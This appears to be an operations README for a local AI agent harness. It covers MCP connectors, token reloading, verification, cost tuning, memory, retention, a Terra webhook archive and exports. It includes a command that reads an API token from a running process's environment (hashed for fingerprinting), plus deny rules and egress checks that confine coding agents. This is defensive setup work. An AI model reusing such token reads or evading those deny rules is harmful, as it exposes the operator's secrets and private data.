`zdr-harness mcp auth slackuser` (it runs the read-only `tools/slack-mcp-auth`).
If `zdr-harness status` shows `needs_auth` or `failed` for Amplitude:

```sh
zdr-harness mcp auth amplitude && zdr-harness restart
```

For BugSnag or PostHog, `connected` is not proof: a bad token surfaces as a
`401` inside a tool result, so check with one real question per server.

### Reflowing auth after an edit

`{env:...}` is resolved once, when the server starts, so editing the secrets
file changes nothing until that process restarts. Reloading the app's web UI
does not do it. Either of these does:

```sh
zdr-harness reload-auth      # restart, fingerprints, and probe each token's API
```

In the app, **⇧⌘R** (View or Harness → Reload Auth) restarts the service and
reloads once healthy. Plain **⌘R** does it too whenever the secrets file is
newer than the running server, so a page reload cannot silently keep an old
token; the title bar shows `secrets changed (⇧⌘R)` while that is true.

`zdr-harness status` and `reload-auth` print the live secrets path and a
length plus SHA-256 prefix per key. Those fingerprints are how you tell an edit
landed in the file the server actually reads — comparing them against the
running process is the check that catches a token edited in the wrong file:

```sh
ps -Eww -p "$(pgrep -f 'opencode.exe serve')" | tr ' ' '\n' |
  grep '^KICKOFF_POSTHOG_TOKEN=' | cut -d= -f2- | shasum -a 256 | cut -c1-12
```

`zdr-harness set-token <KEY>` is the alternative to an editor: hidden prompt,
one line rewritten in place, restart and re-check, fingerprint printed.

## Upgrading OpenCode

Deliberately only. Read the release notes (watch for the V2 core and the
Responses WebSocket / `previous_response_id` path), then:

1. `npm i --prefix ~/.zdr-harness/opt opencode-ai@<version>` and bump
   `OPENCODE_VERSION` in the wrapper.
2. Re-check the source for new config dirs, npm installs, telemetry or proxies.
3. Re-run every step in **Verification**.

## Verification

Run all of these after setup and after any upgrade or change to the wrapper,
config or app.

1. **Key isolation.** `ps -Eww -p "$(pgrep -f 'opencode.exe serve')" | tr ' ' '\n' | grep -c _API_KEY=` → `1`,
   and its SHA-256 prefix matches the ZDR key in 1Password, not `launchctl getenv OPENAI_API_KEY`.
2. **Effective state** (authenticated `curl` with `x-opencode-directory: ~/.zdr-harness/work`):
   `GET /config/providers` → only `openai`; `GET /agent` → `zdr` plus hidden
   `compaction`/`summary`/`title`; `GET /mcp` → all three `connected`; no auth →
   `401`. Then ask one aggregate question per server: `connected` does not prove
   the credential works.
3. **Tool denial.** Ask it to read `/etc/hosts` and run `ls` → no tool parts in
   the reply, and it says it has no such tools.
4. **Egress.** Sample `lsof -nP -iTCP -a -p <pid>` across a restart and a prompt
   that uses both MCP servers. Allowed: `api.openai.com`, `mcp.amplitude.com`,
   `bugsnag.mcp.smartbear.com`, `oauth.bugsnag.com`, `mcp.slack.com`. Anything else (npm
   `104.16.x.34`, `*.opencode.ai`, GitHub, PostHog, Sentry) is a failure.
5. **ZDR probe.** A Responses call with `store: true` using the harness key must
   return `store: false`, and fetching the response ID must return 404.
6. **End to end.** `zdr_ask` an aggregate question from Claude Code, ask a
   follow-up with the same `session_id`, and open the session in the app.
7. **App build.** `zdr-harness app-build --force`, then
   `codesign --verify --deep --strict ~/Applications/ZDR\ Harness.app`, and grep
   the bundle (including `strings` of the binary) for the first 16 characters of
   the password and 24 of the key → 0 hits.
8. **App self-test.** Start a loopback listener that logs every connection on a
   spare port, run `--self-test --canary-port <port>` and
   `--self-test --canary-port <port> --session <id>` → `allPass` and an empty
   listener log.
9. **App egress.** With the app open on a session while a prompt streams, sample
   `lsof -nP -iTCP -a -p` for `ZDRHarness` and its `com.apple.WebKit.*`
   processes (the ones holding `com.taylor.zdr-harness.app` files) → only
   `127.0.0.1:4096` (plus the self-test's own loopback canary if one is running).
10. **Lambda logs.** `list_groups` returns only production groups, and a
    staging group name is refused by the server rather than by AWS.
11. **App failure states.** `launchctl bootout gui/$(id -u)/com.taylor.zdr-harness`,
    run `--self-test-recovery` → `allPass`, then `zdr-harness status` healthy.

## Cost

The harness pays API rates for every token, and its callers are agents that
are themselves waiting, so it is tuned to spend where the answer changes and
nowhere else — with quality winning any conflict. Measured over the first 51
sessions (2026-09-17 → 24, all on `gpt-5.5`): 5.9M fresh input tokens, 61M
cache-read tokens, 272k output, 232k reasoning — roughly $75, and **half of it
was cache reads**: every turn re-sends the whole context, and the context was
mostly old tool output the agent never looked at again. The largest outputs
were Amplitude taxonomy dumps (17k chars mean, 50k max), BugSnag `get_error`
(17k mean) and `list_project_errors` × 184 calls, and one `get-tx-reference`
at 47k.

What that bought, in `opencode.json` and the prompts:

- `compaction.prune: true` drops old tool outputs from the context once they
  are behind the conversation; `compaction.auto` stays on. Compaction
  summaries are written by `gpt-5.4-mini` (`agent.compaction.model`), not the
  main model.
- `variant: medium` on both agents pins reasoning effort at the model
  default rather than letting it drift; `low` is a one-word change if the
  answers stay good, `high` if they do not. `steps: 60` caps tool iterations
  per turn — one early session took 261 calls, which is a lost agent, not a
  thorough one.
- The prompts' "Working style" now says how to be cheap without being wrong:
  memory first, small `perPage`/`limit`, aggregate in the query, one
  well-formed query over three exploratory ones, stop when answered, tight
  answers, and write the shape that worked to memory so the next session
  skips the exploration.
- Memory is reconciled, not just appended. The store was consolidated on
  2026-09-24 from nine topics of dated fragments into six dense ones (one per
  system) with the obsolete Cloudinary notes removed; the originals are in
  `~/.zdr-harness/memory-archive/`. The prompts ask the agent to write
  corrections into the same topic so a stale entry cannot be acted on.

Measured the same day on two identical questions, before and after (gpt-5.5
list prices; cache reads at a tenth of input):

| Question | Before | After | Change |
|---|---|---|---|
| Calls/day vs generate-call-notes errors (DB + CloudWatch) | 24k in, 229k cache, 5 turns, 22k chars of tool output — ≈ $0.31 | 8k in, 282k cache, 6 turns, 6k chars — ≈ $0.25 | −65% fresh input |
| 14-day call rate by coach caseload band (DB, 3 joins) | 36k in, 688k cache, 13 turns, 11 queries — ≈ $0.60 | 23k in, 369k cache, 8 turns, 4 queries — ≈ $0.35 | −41% |

The second answer was identical and named the exact flag columns; the first
was *more* correct after: the baseline had reported hundreds of errors a day
that an Insights count over the same window could not reproduce (one line in
seven days), and the harness memory now says so. Efficiency came from memory
(the exact log group and the joins were already known) and from fewer, better
formed queries, not from thinner reasoning.

Sessions record tokens per assistant message; repeat the measure from
`GET /session/{id}/message` (`info.tokens`, and tool parts' `state.output`).

## Memory

`~/.zdr-harness/memory/` is the part meant to last: one Markdown file per topic,
written through `harness_memory_write` and read with `harness_memory_search`,
`harness_memory_list` and `harness_memory_read`. Both agents share it, so a
query shape worked out in the app is there for a relayed question later.

Memory outlives the data it came from, so the server scrubs every note on the
way in — emails, phone numbers, UUIDs and `user_id:`-style codes become
placeholders — and both prompts say to record the pattern, not the person.
Prune never touches it.

## Data retention

`~/.zdr-harness/xdg/data/opencode/opencode.db` and `log/` keep full sessions,
including raw Amplitude, BugSnag, PostHog and CloudWatch output, on this Mac.

- **Sessions prune at 14 days.** `com.taylor.zdr-harness-prune` runs
  `zdr-harness prune` daily at 03:30 and logs to `~/.zdr-harness/logs/prune.log`.
  Run it by hand with `zdr-harness prune [--days N]`, `--dry-run` first.
- **The store is kept private.** `zdr-harness serve` chmods
  `xdg/data/opencode` to 700 and `opencode.db*` to 600 on every start, because
  OpenCode creates them 755/644. This stops other accounts, not another process
  running as you — the harness, the app and every coding agent share one uid, so
  there is no hard boundary here by design.
- **Tell your other agents to stay out.** A `Read(~/.zdr-harness/**)` deny rule
  in Claude Code and its Codex equivalent costs nothing and turns an accidental
  read into a refusal. Those are your config files, so they are not set here.
- Sessions that touched the production database go after 7 days instead of
  14: `prune` fetches each candidate's messages and looks for a `kickoffdb_*`
  tool part.
- Exports (`~/.zdr-harness/exports`: transcript exports, fixture packages,
  source pages, review files) are **kept until archived**. An archived export
  is deleted 7 days after archiving (`--archive-days`); see Exports below.
- Classifier jobs started here (`~/.zdr-harness/classifier/jobs`) go after 7
  days (`--db-days`); the classifier's jobs from other harnesses go after 14
  (`--days`). Its profiles are kept, like memory.
- Memory under `~/.zdr-harness/memory/` is deliberately exempt from all of this.

## Terra webhook payloads

`kickoffdb_terra_payload_days`, `kickoffdb_terra_payload_get`,
`kickoffdb_terra_scopes_export` and `kickoffdb_terra_scopes_export_status`
read the raw Terra webhook archive (`kickoff-terra-event-payloads-production`,
us-west-1). Code is in `mcps/kickoff-db/terra-payloads.mjs`, with tests
against a fake S3 in `test/terra-payloads.test.mjs`.

**Why it exists.** A wearable connection's granted scopes are not stored in
the database. They exist only in the payloads, as `user.scopes`.

**The data.**
- The bucket keeps 30 days (lifecycle rule `expire-terra-payloads`): about
  3.8 TB and 6.2M objects.
- Encryption is SSE-S3, so the policy needs no KMS statement.
- Keys look like `production/<YYYY-MM-DD>/<uuid>.json`.
- Every payload pairs a Kickoff client id (`user.reference_id`) with health
  data.

**Walls.**
- The bucket, the `production/` prefix and the key shape are fixed in code
  before any request is made.
- IAM grants `s3:ListBucket` on prefix `production/*` and `s3:GetObject` on
  `production/*` only (`iam/zdr-harness-policy.json`, statements
  `ListTerraEventPayloads` and `ReadTerraEventPayloads`).
- A single payload read is capped at 5 MB.

**The scopes export.**
- It reads newest day first and smallest objects first, keeping each Terra
  user's latest provider, scopes, active flag and last event.
- It stops at `target_users`, `max_objects` (default 50,000), or after
  `saturation` objects in a row bring no new user. It never downloads the
  bucket.
- It writes a `ts_<id>.jsonl` export (kept until archived) and returns stats
  only.
- Scopes are always empty for APPLE, MYFITNESSPAL, CRONOMETER, PELOTON and
  COROS.

Stored data rows stay database questions (`terra_users`,
`client_integration_*`).

## Terra archive

The bucket deletes payloads after 30 days, and a day of them is larger than
this Mac's free disk. The archive keeps the part only the payloads hold, for
good, in `~/.zdr-harness/archives/terra-payloads/archive.db` (SQLite, 700/600;
it holds Terra user ids, Kickoff reference ids and connection events, so treat
it like an export). Code: `mcps/kickoff-db/terra-archive.mjs` (engine),
`terra-archive-cli.mjs` (runner), tests in `test/terra-archive.test.mjs`.

**What it keeps.** For every payload it reads only the first 4 KB (HTTP
Range); the `type` and `user` block always sit there, with a 64 KB and then a
full read as fallbacks.
- `user_states`: one row per distinct provider, scopes and active state of a
  connection, with first and last seen. This is the scope history.
- `user_day`: events and bytes per user, day and event type.
- `conn_events`: connection events in full (auth, deauth, user_reauth,
  permission_change, connection_error, access_revoked).
- Health data itself is not kept; stored rows are in the database already.

**How a run works.**
- Oldest unfinished day first, because it expires first.
- Each day is listed, then only keys not yet done are fetched. Days inside the
  overlap window (default 3) are re-listed on every run to catch late keys.
- A day older than the window with nothing pending is sealed: its key list is
  dropped and it is never listed again.
- Concurrency starts at 32, grows by 8 after 200 straight successes up to 128,
  and halves on SlowDown, 5xx, 429 or connection errors. Each request retries
  3 times with jittered backoff. A key that fails for any other reason gets one
  try per run and is counted failed after 5 runs.
- A run stops cleanly at its time budget, under 15 GB free disk, or on
  SIGTERM, and the next run resumes where it stopped. One run at a time (PID
  lock in the archive directory).
- AccessDenied stops the run at once with the IAM pointer.

**What it survives (2026-10-14).** Every commit is a SQLite transaction, so a
run can die at any point and lose at most the batch in flight.
- *Network outage:* every request has a 30 s deadline (60 s for a list page),
  headers and body included, so a stalled socket fails instead of hanging. A
  payload still failing on the network after its retries is deferred, left
  pending with no attempt counted. When nothing gets through, the run pauses
  and probes S3 (15 s, 30 s … 5 min), resumes when it answers and resets
  concurrency, and ends as "network down" after 20 minutes without an answer.
  A key that keeps failing while others succeed counts as failed after 3
  deferrals, so one bad object cannot loop.
- *Crash, kill, sleep, reboot:* the lock records the boot session and its
  process, so a lock left by a dead process or a previous boot is ignored. A
  run left "running" is marked crashed by the next run or tick. A watchdog
  ends a run that makes no progress for 10 minutes; the next tick resumes it.
- *Repeated trouble:* troubled runs (failed, crashed, network down, watchdog)
  back off 15 min, 30, 60 … up to 4 h, and 6 h after AccessDenied, which
  needs a human.

**Running it.**
- The LaunchAgent `com.taylor.zdr-harness-terra-archive` runs
  `terra-archive tick` every 30 minutes and at login, under `caffeinate -i`
  (`src/launchd/`). The tick decides from the archive itself (`decideTick` in
  `terra-archive.mjs`): it runs when days are unsealed (catching up), when the
  last complete pass is over 6 h old (refresh), or when a backoff has expired,
  each with a 120-minute budget. Otherwise it exits in well under a second
  with no network call, so a current archive costs nothing.
- `zdr-harness terra-archive status | runs | log [run_id] | tick | start | stop | run [--max-minutes N --overlap-days N --days d1,d2] | export`.
  `status` leads with a `health` line: current, due, running, backing off
  (with the next try), paused at the disk floor, or "scheduler silent" when no
  tick has run for 2 h.
- Harness tools: `terra_archive_status`, `terra_archive_start`,
  `terra_archive_scopes_export` (writes a `ts_` export).

**Watching it.** Every run writes `~/.zdr-harness/logs/terra-archive/<run_id>.jsonl`:
start, each day listed, progress per 2,000 objects (rate, retries, throttles,
concurrency), concurrency changes, sealed days, and an end line with the
summary and stop reason, plus outage, watchdog and reconcile events. The last
tick's decision is in `tick.json` beside them. Logs hold counts, days and error
codes only, never ids, and are kept 30 days. `terra-archive runs` gives one line per run, which is the place to spot
a needed change (repeated throttling, a budget that never finishes, failures).

## Exports

Since 2026-10-12 the `exports` MCP (`mcps/exports/`) manages everything the
tools write under `~/.zdr-harness/exports`. It never reads contents.

| Tool | Does |
|---|---|
| `exports_list` | id, kind, status, absolute path, size, files, last change, and the deletion date of archived ones |
| `exports_archive` | marks exports archived; the nightly prune deletes them 7 days later |
| `exports_unarchive` | returns them to active (kept indefinitely) |
| `exports_delete` | deletes now |

- **Kinds:** `tx_` transcript exports, `fp_` fixture packages, `sp_` source
  pages, `rv_` operational-review files. Nothing else can be touched;
  unknown files are listed as unmanaged at most. Fixture release receipts
  live outside exports, root-owned, in
  `/Library/Application Support/zdr-harness/fixture-approvals/`
  (`zdr-harness approve`).
- **Bulk and idempotent:** every write takes `ids` (up to 5000) or a `select`
  filter (`kind`, `status`, `modified_before`), plus `dry_run`. Archiving
  something already archived, or deleting something already gone, reports
  that and changes nothing.
- **How archiving works:** it is a marker in `exports/.state/archive.json`,
  written atomically under a lock. Nothing moves, so package paths stay
  valid.
- **Safety:** symlinks are refused and paths are confined to the root. Tests
  are in `mcps/exports/test/`.
- **From a shell:** `zdr-harness exports list|archive|unarchive|delete|prune`
  does the same.
- **Handing an export to Taylor:** when an outside agent asks for an export
  through `zdr_ask`, the bridge answers with its id and path for Taylor to
  open (`open -R "<path>"`), never its contents.
- **Keeping agents out:** Claude Code denies its file tools under
  `~/.zdr-harness/exports`; the global agent rules say the same for shells
  and Codex. A shell running as Taylor can still read the folder, so this is
  a guard against accidental reads, not a sandbox.

## Call Guidance fixture package tool

`kickoffdb_fixture_package` supplies Data Loader's missing protected writer.
It is explicitly allowed for both ZDR agents; built-in shell and arbitrary
file/edit tools remain denied. See [tool workflow](mcps/kickoff-db/FIXTURE-PACKAGES.md).
The production database remains read-only. Package creation is a local,
protected staging write and does not authorize exporting clinical data.

Data Loader also has fixed pinned contract/source access, exact call ordinals,
local-day/nutrition helpers, bounded full-cell source capture, shared catalogs
and durable chunk/checkpoint recovery. The direct analyst has 240 steps; the
bridge agent retains 60. See the workflow above for limits and review gates.
